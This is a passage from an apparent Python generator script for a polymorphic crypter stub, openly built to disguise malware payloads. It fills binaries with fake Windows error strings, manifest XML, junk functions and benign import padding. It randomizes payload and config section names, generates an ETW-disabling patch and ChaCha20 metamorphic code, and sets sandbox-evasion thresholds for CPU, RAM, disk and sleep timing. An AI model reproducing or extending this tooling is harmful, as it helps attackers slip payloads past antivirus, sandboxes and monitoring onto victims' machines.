    "The system cannot read from the specified device.",
    "A device attached to the system is not functioning.",
    "The process cannot access the file because it is being used by another process.",
    "The process cannot access the file because another process has locked a portion of the file.",
    "The wrong diskette is in the drive.",
    "The network resource type is not correct.",
    "The network name cannot be found.",
    "The specified network password is not correct.",
    "The network path was not found.",
    "Not enough server storage is available to process this command.",
    "The specified server cannot perform the requested operation.",
    "An unexpected network error occurred.",
    "The remote computer is not available.",
    "A duplicate name exists on the network.",
    "The network BIOS session limit was exceeded.",
    "The remote server has been paused or is in the process of being started.",
    "No more connections can be made to this remote computer.",
    "The specified print monitor is unknown.",
    "The specified printer driver is currently in use.",
    "The specified network name is no longer available.",
    "The service database is locked.",
    "The service has returned a service-specific error code.",
    "The process terminated unexpectedly.",
    "The dependency service or group failed to start.",
    "The service did not start due to a logon failure.",
    "The service has been marked for deletion.",
    "The specified service already exists.",
    "An exception occurred in the service when handling the control request.",
    "The system is shutting down.",
    "Unable to abort the system shutdown because no shutdown was in progress.",
    "The requested operation cannot be performed in full-screen mode.",
    "An attempt was made to reference a token that does not exist.",
    "The configuration registry database is corrupt.",
    "The configuration registry key is invalid.",
    "The configuration registry key could not be opened.",
    "The configuration registry key could not be read.",
    "The configuration registry key could not be written.",
    "One of the files in the registry database had to be recovered.",
    "The registry is corrupted. The structure of one of the files containing registry data is corrupted.",
    "An I/O operation initiated by the registry failed unrecoverably.",
    "The system has attempted to load or restore a file into the registry.",
    "An illegal character was encountered.",
    "The file cannot be opened because it is being deleted.",
    "Too many posts were made to a semaphore.",
    "Only part of a ReadProcessMemory or WriteProcessMemory request was completed.",
    "The oplock request is denied.",
    "An invalid oplock acknowledgment was received by the system.",
    "Windows cannot find the network path.",
    "Your organization used Device Guard to block this app.",
    "The system detected an overrun of a stack-based buffer in this application.",
    "Initialization of the dynamic link library failed. The process is terminating abnormally.",
    "A DLL initialization routine failed.",
    "The RPC protocol sequence is not supported.",
    "The RPC server is unavailable.",
    "The object UUID has already been registered.",
    "A security package specific error occurred.",
    "The transport connection is now disconnected.",
    "The buffer is too small.",
    "The format of the specified computer name is invalid.",
    "The format of the specified domain name is invalid.",
    "A certificate chain could not be built to a trusted root authority.",
    "The revocation function was unable to check revocation for the certificate.",
    "The function requested is not supported.",
    "Loading the device driver failed.",
    "The transport has already been registered.",
    "The service being accessed is licensed for a particular number of connections.",
    "The redirector is in use and cannot be unloaded.",
    "The specified printer driver was not found on the system.",
    "An unknown printer driver was requested.",
    "The print processor is unknown.",
    "The specified separator file is invalid.",
    "The specified priority is invalid.",
    "No default message is available for Windows Error 0x%1.",
    "Logon failure: unknown user name or bad password.",
    "Logon failure: user account restriction.",
    "Logon failure: account logon time restriction violation.",
    "Logon failure: the user has not been granted the requested logon type at this computer.",
    "A specified logon session does not exist. It may already have been terminated.",
    "A required privilege is not held by the client.",
    "Insufficient system resources exist to complete the requested service.",
    "An invalid parameter was passed to a service or function.",
    "The system call level is not correct.",
    "The filename or extension is too long.",
    "Cannot create a file when that file already exists.",
    "The directory is not empty.",
    "An internal error occurred.",
    "The device does not exist.",
    "Not all privileges or groups referenced are assigned to the caller.",
    "Partial copy of ReadProcessMemory or WriteProcessMemory was completed.",
    "Cannot nest calls to LoadModule.",
    "The image file is valid, but is for a machine type other than the current machine.",
    "The pipe state is invalid.",
    "All pipe instances are busy.",
    "The pipe is being closed.",
    "No process is on the other end of the pipe.",
    "More data is available.",
    "The session was canceled.",
    "The specified extended attribute name was invalid.",
    "The extended attributes are inconsistent.",
    "No more data is available.",
    "The copy functions cannot be used.",
    "The directory name is invalid.",
    "The extended attributes did not fit in the buffer.",
    "The mounted file system does not support extended attributes.",
    "An attempt has been made to operate on an extended attribute marker.",
    "This debug event is a fatal error.",
    "This debug event is a warning.",
    "A real-mode application issued a floating-point instruction.",
    "An error occurred applying the security descriptor.",
    "There are no more threads to resume.",
    "A process assertion has been hit.",
    "The specified resource manager made no changes or updates to the resource.",
    "There is nothing to publish.",
    "The callback function must be invoked inline.",
    "The token is already in use as a primary token.",
    "An attempt was made to connect to a named pipe that is already connected.",
    "Element not found.",
    "There was no match for the specified key in the index.",
    "The property set specified does not exist on the object.",
    "The point passed to GetMouseMovePoints is not in the buffer.",
    "The tracking (workstation) service is not running.",
    "The volume ID could not be found.",
    "Unable to remove the file to be replaced.",
    "Unable to move the replacement file to the file to be replaced.",
    "Unable to move the replacement file to the file to be replaced. The name of the replacement file is valid.",
    "The process is terminated.",
    "Application verifier has found an error in the current process.",
    "The calling thread is already in a callback.",
    "A certificate was explicitly revoked by its issuer.",
    "The process is using a SID that is too long for the operation.",
    "The process default activation context and the one referred by the manifest are different.",
    "The encoding requested is not recognized.",
    "The object has changed since it was last read.",
    "The object must be read again.",
    "The requested action was aborted.",
    "An error occurred during validation.",
    "The operation was blocked because a dependent transaction exists.",
    "The format of the file is not recognized.",
    "The path does not exist.",
    "Windows Sockets initialization error.",
    "A blocking Windows Sockets operation was interrupted.",
    "An established connection was aborted by the software in your host machine.",
    "An existing connection was forcibly closed by the remote host.",
    "A connection attempt failed because the connected party did not properly respond after a period of time.",
    "Windows could not search for new updates.",
    "Windows Update encountered an unknown error.",
    "The component store has been corrupted.",
    "The manifest is damaged.",
    "The component store metadata file is corrupted.",
    "The assembly is not recognized.",
    "The feature is not present.",
    "The assembly reference is not matched.",
    "The hardware has reported an uncorrectable memory error.",
    "Windows has finished checking your disk.",
    "The Plug and Play Service terminated the program.",
    "The program does not have a valid certificate.",
    "The system is in the process of shutting down.",
    "Task Manager has been disabled by your administrator.",
    "The caller has specified that the service will not be stopped.",
    "Debugger terminated the thread.",
    "Debugger terminated the process.",
    "Debug control C was sent to the process.",
    "Debug control break was sent to the process.",
    "Debug: Process was killed when a deadline was reached.",
    "Windows Firewall is turned off.",
    "Automatic Updates is turned off.",
    "Windows Defender is turned off.",
    "No antivirus software was detected.",
    "Windows Security Center cannot perform an action.",
    "Your computer is at risk. Windows Firewall is turned off.",
    "WARNING: Internet communication is limited.",
    "Please check your network settings.",
    "Connecting to the service...",
    "Verifying account information...",
    "Looking for available updates...",
    "Downloading updates...",
    "Installing updates...",
    "Checking for solutions to problems...",
    "Preparing to configure Windows. Do not turn off your computer.",
    "Please wait while Windows configures updates.",
    "Success.",
    "The message resource is present but the message is not found.",
    "The message resource is present but the message was not formatted.",
    "Manifest parsing error: The manifest file is missing.",
]

PADDING_XML_FRAGMENTS = [
    '<?xml version="1.0" encoding="utf-8"?>\n<configuration>\n  <runtime>\n    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">\n      <dependentAssembly>\n        <assemblyIdentity name="System.Runtime" publicKeyToken="b03f5f7f11d50a3a" culture="neutral"/>\n        <bindingRedirect oldVersion="0.0.0.0-4.2.2.0" newVersion="4.2.2.0"/>\n      </dependentAssembly>\n    </assemblyBinding>\n  </runtime>\n</configuration>',
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">\n  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">\n    <security>\n      <requestedPrivileges>\n        <requestedExecutionLevel level="asInvoker" uiAccess="false"/>\n      </requestedPrivileges>\n    </security>\n  </trustInfo>\n</assembly>',
    '<AppSettings>\n  <add key="EnableDiagnostics" value="false"/>\n  <add key="TraceLevel" value="Warning"/>\n  <add key="MaxBufferSize" value="65536"/>\n  <add key="ConnectionTimeout" value="30000"/>\n  <add key="RetryCount" value="3"/>\n  <add key="DefaultCulture" value="en-US"/>\n</AppSettings>',
    '<PropertyGroup Condition="\'$(Configuration)|$(Platform)\'==\'Release|x64\'">\n  <DebugType>pdbonly</DebugType>\n  <Optimize>true</Optimize>\n  <OutputPath>bin\\Release\\</OutputPath>\n  <DefineConstants>TRACE;NDEBUG</DefineConstants>\n  <ErrorReport>prompt</ErrorReport>\n  <WarningLevel>4</WarningLevel>\n  <Prefer32Bit>false</Prefer32Bit>\n</PropertyGroup>',
    '<dependency>\n  <dependentAssembly>\n    <assemblyIdentity type="win32" name="Microsoft.Windows.Common-Controls"\n      version="6.0.0.0" processorArchitecture="*" publicKeyToken="6595b64144ccf1df"\n      language="*"/>\n  </dependentAssembly>\n</dependency>',
    '<?xml version="1.0" encoding="utf-8"?>\n<configuration>\n  <system.diagnostics>\n    <sources>\n      <source name="TraceSourceApp" switchName="sourceSwitch" switchType="System.Diagnostics.SourceSwitch">\n        <listeners>\n          <add name="console" type="System.Diagnostics.ConsoleTraceListener"/>\n          <remove name="Default"/>\n        </listeners>\n      </source>\n    </sources>\n    <switches>\n      <add name="sourceSwitch" value="Warning"/>\n    </switches>\n  </system.diagnostics>\n</configuration>',
]


def generate_padding_data(outdir, target_size_kb=None):
    """Generate stub_poly_padding.c + stub_poly_padding.h with realistic .rdata content."""
    if target_size_kb is None:
        target_size_kb = random.randint(150, 400)

    target_bytes = target_size_kb * 1024

    # Allocate budget: ~60% strings, ~20% integers, ~10% XML, ~10% misc
    string_budget = int(target_bytes * 0.60)
    int_budget = int(target_bytes * 0.20)
    xml_budget = int(target_bytes * 0.10)

    c_lines = []
    c_lines.append("/* Auto-generated by generate_poly_stub.py — DO NOT EDIT */")
    c_lines.append("/* Realistic .rdata padding to normalize binary size */")
    c_lines.append("#include <windows.h>")
    c_lines.append("#include <stdint.h>")
    c_lines.append("")
    c_lines.append("volatile uint32_t g_padding_state = 0;")
    c_lines.append("")

    total_generated = 0

    # --- String tables ---
    c_lines.append("/* Windows error messages and diagnostic strings */")
    str_array_count = 0
    current_batch = []
    current_batch_size = 0

    # Shuffle and repeat pool to fill budget
    pool = list(PADDING_STRINGS_POOL)
    random.shuffle(pool)
    pool_idx = 0

    while total_generated < string_budget:
        s = pool[pool_idx % len(pool)]
        pool_idx += 1
        # Add minor variation to prevent exact dedup
        if pool_idx > len(pool):
            s = s.rstrip('.') + random.choice(['.', '!', '...', ' '])

        escaped = s.replace('\\', '\\\\').replace('"', '\\"').replace('\n', '\\n')
        entry_size = len(s) + 1  # +1 for null terminator
        current_batch.append(f'    "{escaped}"')
        current_batch_size += entry_size

        if current_batch_size >= 4096 or total_generated + current_batch_size >= string_budget:
            c_lines.append(f"__attribute__((used)) const char * const g_pad_strtbl_{str_array_count}[] = {{")
            c_lines.append(",\n".join(current_batch))
            c_lines.append("};")
            c_lines.append(f"#define G_PAD_STRTBL_{str_array_count}_COUNT {len(current_batch)}")
            c_lines.append("")
            total_generated += current_batch_size
            str_array_count += 1
            current_batch = []
            current_batch_size = 0

    if current_batch:
        c_lines.append(f"__attribute__((used)) const char * const g_pad_strtbl_{str_array_count}[] = {{")
        c_lines.append(",\n".join(current_batch))
        c_lines.append("};")
        c_lines.append(f"#define G_PAD_STRTBL_{str_array_count}_COUNT {len(current_batch)}")
        c_lines.append("")
        total_generated += current_batch_size
        str_array_count += 1

    # --- Integer tables (locale IDs, error codes, version constants) ---
    c_lines.append("/* Locale IDs, error codes, and version constants */")
    int_array_count = 0
    while total_generated < string_budget + int_budget:
        batch_size = random.randint(64, 256)
        values = []
        table_type = random.choice(["locale", "error", "version"])
        for _ in range(batch_size):
            if table_type == "locale":
                values.append(f"0x{random.choice([0x0409, 0x0809, 0x0407, 0x040C, 0x0411, 0x0419, 0x0404, 0x0804, 0x0C09, 0x1009, 0x0416, 0x0816, 0x040A, 0x080A, 0x0410, 0x0413]):04X}u")
            elif table_type == "error":
                values.append(f"0x{random.randint(0, 0x3FFF):08X}u")
            else:
                major = random.choice([6, 10])
                minor = random.randint(0, 3)
                build = random.randint(7600, 26100)
                values.append(f"0x{(major << 24 | minor << 16 | build):08X}u")

        c_lines.append(f"__attribute__((used)) const uint32_t g_pad_inttbl_{int_array_count}[] = {{")
        # Format 8 per line
        for i in range(0, len(values), 8):
            chunk = values[i:i+8]
            c_lines.append("    " + ", ".join(chunk) + ",")
        c_lines.append("};")
        c_lines.append(f"#define G_PAD_INTTBL_{int_array_count}_COUNT {len(values)}")
        c_lines.append("")
        total_generated += batch_size * 4
        int_array_count += 1

    # --- XML fragments ---
    c_lines.append("/* Configuration and manifest XML fragments */")
    xml_selected = random.sample(PADDING_XML_FRAGMENTS, min(len(PADDING_XML_FRAGMENTS), 4))
    for xi, xml in enumerate(xml_selected):
        escaped = xml.replace('\\', '\\\\').replace('"', '\\"').replace('\n', '\\n')
        c_lines.append(f'__attribute__((used)) const char g_pad_xml_{xi}[] = "{escaped}";')
        total_generated += len(xml)
    c_lines.append("")

    # --- Reference function to prevent linker stripping ---
    c_lines.append("/* Touch function — prevents linker from stripping .rdata */")
    c_lines.append("void padding_touch(void) {")
    c_lines.append("    volatile uint32_t acc = 0;")

    # Touch string tables
    for i in range(str_array_count):
        c_lines.append(f"    for (int i = 0; i < G_PAD_STRTBL_{i}_COUNT && i < 2; i++)")
        c_lines.append(f"        acc += (uint32_t)(uintptr_t)g_pad_strtbl_{i}[i];")

    # Touch int tables
    for i in range(int_array_count):
        c_lines.append(f"    acc += g_pad_inttbl_{i}[0];")

    # Touch XML
    for xi in range(len(xml_selected)):
        c_lines.append(f"    acc += (uint32_t)g_pad_xml_{xi}[0];")

    c_lines.append("    g_padding_state = acc;")
    c_lines.append("}")
    c_lines.append("")

    # Write .c file
    c_path = os.path.join(outdir, "stub_poly_padding.c")
    with open(c_path, "w", newline="\n") as f:
        f.write("\n".join(c_lines))

    # Write .h file
    h_lines = []
    h_lines.append("/* Auto-generated by generate_poly_stub.py — DO NOT EDIT */")
    h_lines.append("#ifndef STUB_POLY_PADDING_H")
    h_lines.append("#define STUB_POLY_PADDING_H")
    h_lines.append("")
    h_lines.append("void padding_touch(void);")
    h_lines.append("")
    h_lines.append("#endif /* STUB_POLY_PADDING_H */")
    h_lines.append("")

    h_path = os.path.join(outdir, "stub_poly_padding.h")
    with open(h_path, "w", newline="\n") as f:
        f.write("\n".join(h_lines))

    return target_size_kb, c_path, h_path


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(description="Polymorphic stub generator")
    parser.add_argument("--outdir", required=True, help="Output directory for generated files")
    parser.add_argument("--tools-dir", default=None,
                        help="Path to agent/tools/ (for icon). Default: script's directory")
    args = parser.parse_args()

    os.makedirs(args.outdir, exist_ok=True)
    tools_dir = args.tools_dir or os.path.dirname(os.path.abspath(__file__))

    # Pick a random algorithm
    algo = pick_algorithm()

    # Compute constants with collision detection
    constants = compute_constants(algo)

    # Generate hash header
    header = generate_hash_header(algo, constants)
    header_path = os.path.join(args.outdir, "stub_poly_hash.h")
    with open(header_path, "w", newline="\n") as f:
        f.write(header)

    # Generate junk functions (40-80 random count for .text bulk)
    junk_count = random.randint(40, 80)
    junk = generate_junk_functions(junk_count)
    junk_path = os.path.join(args.outdir, "stub_poly_junk.c")
    with open(junk_path, "w", newline="\n") as f:
        f.write(junk)

    # ── Generate per-build config (stub + crypter shared) ──
    magic = random.randint(0x10000000, 0xFFFFFFF0)
    cfg_section = _random_section_name() if random.random() < 0.10 else random.choice(CFG_SECTION_POOL)
    pay_section = _random_section_name() if random.random() < 0.10 else random.choice(PAY_SECTION_POOL)
    charset = generate_shuffled_charset()
    chacha_init_lines = generate_chacha_init_code()
    etw_patch, etw_size = generate_etw_patch_code()

    # LCG parameters for entropy pad (must match between stub and crypter)
    # Known-good full-period LCG multipliers (Knuth, Numerical Recipes, etc.)
    lcg_mult_pool = [
        0x41C64E6D,  # Numerical Recipes
        0x6C078965,  # Mersenne-related
        0x019660D,   # MINSTD
        0x5D588B65,  # Turbo Pascal
        0x0005DEEC,  # Java (lower 32)
        0x343FD,     # MSVC
        0x3C6EF35F,  # GCC glibc (lower 32)
        0x41A7,      # Park-Miller
    ]
    lcg_mult = random.choice(lcg_mult_pool)
    lcg_inc = random.randrange(1, 0xFFFF, 2)  # odd increment for full period
    lcg_shift = random.choice([15, 16, 17])

    # Sandbox thresholds with realistic randomization
    sb_min_cpu = random.randint(2, 3)
    sb_min_ram_gb = random.choice([2, 3, 4])
    sb_min_disk_gb = random.choice([40, 50, 60, 80])
    sb_sleep_ms = random.choice([300, 400, 500, 600, 700])
    sb_sleep_min_ms = sb_sleep_ms - random.randint(30, 80)
    sb_min_recent = random.randint(5, 15)

    config_header = generate_stub_config_header(
        magic, cfg_section, pay_section, charset,
        chacha_init_lines, etw_patch, etw_size,
        sb_min_cpu, sb_min_ram_gb, sb_min_disk_gb,
        sb_sleep_ms, sb_sleep_min_ms, sb_min_recent,
        lcg_mult, lcg_inc, lcg_shift,
    )
    config_path = os.path.join(args.outdir, "stub_poly_config.h")
    with open(config_path, "w", newline="\n") as f:
        f.write(config_header)

    # Generate metamorphic function header
    meta_header, meta_unroll, meta_rotl = generate_metamorphic_header(
        lcg_mult, lcg_inc, lcg_shift)
    meta_path = os.path.join(args.outdir, "stub_poly_metamorphic.h")
    with open(meta_path, "w", newline="\n") as f:
        f.write(meta_header)

    # Generate randomized VERSIONINFO resource
    vi_identity, vi_version = generate_versioninfo(args.outdir, tools_dir)

    # Generate IAT padding (12-20 benign API calls)
    iat_count, iat_path = generate_iat_padding(args.outdir)

    # Generate binary size padding (150-400KB .rdata content)
    pad_size_kb, pad_c_path, pad_h_path = generate_padding_data(args.outdir)

    print(f"Algorithm: {algo.name}")
    print(f"Constants: {len(constants)} (no collisions)")
    print(f"Junk functions: {junk_count}")
    print(f"Config magic: 0x{magic:08X}")
    print(f"Config section: {cfg_section}")
    print(f"Payload section: {pay_section}")
    print(f"Charset length: {len(charset)}")
    print(f"ETW patch: {etw_size} bytes")
    print(f"LCG: mult=0x{lcg_mult:08X}, inc=0x{lcg_inc:04X}, shift={lcg_shift}")
    print(f"Sandbox: CPU>={sb_min_cpu}, RAM>={sb_min_ram_gb}GB, Disk>={sb_min_disk_gb}GB")
    print(f"Metamorphic: ChaCha20 unroll={meta_unroll}, ROTL={meta_rotl}")
    print(f"VersionInfo: {vi_identity} ({vi_version})")
    print(f"IAT padding: {iat_count} API calls")
    print(f"Binary padding: ~{pad_size_kb}KB .rdata content")
    print(f"Output: {header_path}")
    print(f"Output: {junk_path}")
    print(f"Output: {config_path}")
    print(f"Output: {meta_path}")
    print(f"Output: {iat_path}")
    print(f"Output: {pad_c_path}")
    print(f"Output: {pad_h_path}")


if __name__ == "__main__":
    main()
